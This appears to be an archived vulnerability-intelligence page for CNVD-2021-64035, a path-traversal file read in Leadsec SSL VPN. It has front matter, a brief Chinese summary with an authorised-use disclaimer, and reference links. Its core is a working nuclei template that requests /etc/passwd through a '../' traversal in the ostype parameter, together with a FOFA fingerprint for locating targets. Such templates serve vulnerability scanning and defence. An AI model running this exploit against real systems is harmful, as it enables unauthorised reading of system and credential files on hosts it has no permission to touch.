---
title: 'CNVD-2021-64035: Leadsec VPN - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Leadsec VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-64035.yaml
biupoc_url: https://poc.biu.life/ti/Ng2Fss-Yf2HBQ3q3AqK9L-evqQ1S4OUO4Onf2DMMV1Ha5uPdhxz5v04kWsHX46CsqxpBaXguEoNx2Ht3e5vynt7lTEsh0yHz6w
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-64035
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-64035.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10211
- https://pentest-tools.com/vulnerabilities-exploits/leadsec-vpn-arbitrary-file-read-cnvd-2021-64035_22943
- https://vulncheck.com/advisories/leadsec-vpn-path-traversal-file-read
- https://nvd.nist.gov/vuln/detail/CVE-2025-34047
- https://www.cve.org/CVERecord?id=CVE-2025-34047
- https://avd.aliyun.com/detail?id=AVD-2025-34047
- https://github.com/advisories/GHSA-f369-pp94-cgwp
---

# CNVD-2021-64035: Leadsec VPN - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ng2Fss-Yf2HBQ3q3AqK9L-evqQ1S4OUO4Onf2DMMV1Ha5uPdhxz5v04kWsHX46CsqxpBaXguEoNx2Ht3e5vynt7lTEsh0yHz6w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Leadsec VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an information leakage vulnerability in the SSL VPN of Beijing Wangyuxingyun Information Technology Co., Ltd., and attackers can use the vulnerability to obtain sensitive information.

## PoC

```yaml
id: CNVD-2021-64035

info:
  name: Leadsec VPN - Arbitrary File Read
  author: xiaoWangSec
  severity: high
  description: |
    There is an information leakage vulnerability in the SSL VPN of Beijing Wangyuxingyun Information Technology Co., Ltd., and attackers can use the vulnerability to obtain sensitive information.
  reference:
    - https://avd.aliyun.com/detail?id=AVD-2021-888761
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-64035
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="-15980305"
  tags: cnvd,cnvd2024,lfi,leadsec,vpn,vuln

http:
  - raw:
      - |
        GET /vpn/user/download/client?ostype=../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "appframe"

      - type: status
        status:
          - 200
# digest: 490a00463044022020cd75e102af386029e06e2a720054aa5d7ab349bcce542ec8e80159385eac4802202dfb2744f0b2a10eb3fb7db7a0bcfad50d7162b28d4816cf957b1c71b9fdec39:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-64035-leadsec-vpn-arbitrary-file-read.yaml`](../../pocs/2025/2025_cnvd-2021-64035-leadsec-vpn-arbitrary-file-read.yaml)


## 参考链接

- https://www.cnvd.org.cn/flaw/show/CNVD-2021-64035
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-64035.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10211
- https://pentest-tools.com/vulnerabilities-exploits/leadsec-vpn-arbitrary-file-read-cnvd-2021-64035_22943
- https://vulncheck.com/advisories/leadsec-vpn-path-traversal-file-read
- https://nvd.nist.gov/vuln/detail/CVE-2025-34047
- https://www.cve.org/CVERecord?id=CVE-2025-34047
- https://avd.aliyun.com/detail?id=AVD-2025-34047
- https://github.com/advisories/GHSA-f369-pp94-cgwp
